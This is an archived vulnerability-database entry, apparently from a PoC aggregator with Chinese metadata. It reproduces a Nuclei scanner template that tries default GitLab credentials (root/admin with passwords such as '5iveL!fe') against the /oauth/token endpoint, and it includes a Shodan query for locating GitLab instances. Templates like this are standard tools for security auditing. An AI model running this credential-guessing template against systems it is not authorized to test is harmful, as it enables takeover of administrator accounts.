---
title: 'gitlab-weak-login: Gitlab Default Login'
cve: ''
severity: 高危
type: ''
vendor: gitlab
product: Gitlab
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gitlab/gitlab-weak-login.yaml
biupoc_url: https://poc.biu.life/ti/bdl28iy_kQIX2Zgb-qUfl-MWO7Y1QuYHSe6JdjT9o2wMdlQxljJIZ6lpTKISKgeBmXejV57SYFvG
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/gitlab_weak_login/
- https://s4e.io/tools/gitlab-weak-login-scanner
- https://github.com/shubham-rooter/Nuclei-custom-templates/blob/main/gitlab-weak-login.yaml
- https://forum.gitlab.com/t/default-root-password-for-gitlab-running-in-a-docker-container/59677
- https://forum.gitlab.com/t/cannot-log-into-new-gitlab-installation/88394
- https://stackoverflow.com/questions/60062065/gitlab-initial-root-password
- https://github.com/sameersbn/docker-gitlab/issues/181
---

# gitlab-weak-login: Gitlab Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bdl28iy_kQIX2Zgb-qUfl-MWO7Y1QuYHSe6JdjT9o2wMdlQxljJIZ6lpTKISKgeBmXejV57SYFvG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gitlab
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Gitlab default login credentials were discovered.

## PoC

```yaml
id: gitlab-weak-login

info:
  name: Gitlab Default Login
  author: Suman_Kar,dwisiswant0
  severity: high
  description: Gitlab default login credentials were discovered.
  reference:
    - https://twitter.com/0xmahmoudJo0/status/1467394090685943809
    - https://git-scm.com/book/en/v2/Git-on-the-Server-GitLab
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:a:gitlab:gitlab:*:*:*:*:*:*:*:*
  metadata:
    max-request: 6
    shodan-query: http.title:"GitLab"
    product: gitlab
    vendor: gitlab
  tags: gitlab,default-login,vuln

http:
  - raw:
      - |
        POST /oauth/token HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Referer: {{BaseURL}}
        content-type: application/json

        {"grant_type":"password","username":"{{username}}","password":"{{password}}"}

    attack: clusterbomb
    payloads:
      username:
        - "root"
        - "admin"
        - "admin@local.host"
      password:
        - "5iveL!fe"
        - "123456789"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - application/json

      - type: word
        part: body
        words:
          - '"access_token":'
          - '"token_type":'
          - '"refresh_token":'
        condition: and
# digest: 4a0a00473045022100e16e7e9cdb02a8e5f15d3930b637a13ea805ed19a4983ca325a489fd333d58d00220145d063bfa81329d31f535bc32bc4b71631b4812c6cce56907c0b4ae883ea2fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitlab-weak-login-gitlab-default-login.yaml`](../../pocs/2025/2025_gitlab-weak-login-gitlab-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gitlab/gitlab-weak-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/gitlab_weak_login/
- https://s4e.io/tools/gitlab-weak-login-scanner
- https://github.com/shubham-rooter/Nuclei-custom-templates/blob/main/gitlab-weak-login.yaml
- https://forum.gitlab.com/t/default-root-password-for-gitlab-running-in-a-docker-container/59677
- https://forum.gitlab.com/t/cannot-log-into-new-gitlab-installation/88394
- https://stackoverflow.com/questions/60062065/gitlab-initial-root-password
- https://github.com/sameersbn/docker-gitlab/issues/181
